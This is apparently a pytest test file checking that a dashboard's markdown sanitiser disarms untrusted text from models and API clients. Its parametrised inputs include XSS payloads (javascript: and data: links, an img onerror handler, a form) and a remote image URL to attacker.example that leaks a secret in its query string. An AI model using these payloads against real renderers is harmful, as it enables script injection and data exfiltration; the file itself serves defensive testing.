"""Rendering helpers: text from models and API clients must never become live HTML in the dashboard."""

import re

import pytest

from colab_bridge.ui import views


@pytest.mark.parametrize("payload", [
    '<svg><a href="javascript:alert(1)"><text>Click</text></a></svg>',
    "[click](javascript:alert(1))",
    "[click]( JavaScript:alert(1))",
    "[click](data:text/html,<script>alert(1)</script>)",
    "![](http://attacker.example/leak?d=secret)",
    "<img src=x onerror=alert(1)>",
    "<form action=http://x><button>Go</button></form>",
])
def test_safe_md_disarms_html_scripts_and_remote_images(payload):
    out = views.safe_md(payload)
    assert "<" not in out  # no tag can open
    assert not re.search(r"\]\(\s*(javascript|data|vbscript)\s*:", out, re.I)
    assert "![" not in out


def test_safe_md_leaves_code_alone():
    text = "Use this:\n```c\n#include <stdio.h>\n```\nand `a<b` inline, but not <b>bold</b>"
    out = views.safe_md(text)
    assert "#include <stdio.h>" in out and "`a<b`" in out and "&lt;b>bold&lt;/b>" in out
    assert views.safe_md("streaming ```py\nif a<b:") == "streaming ```py\nif a<b:"  # fence not closed yet
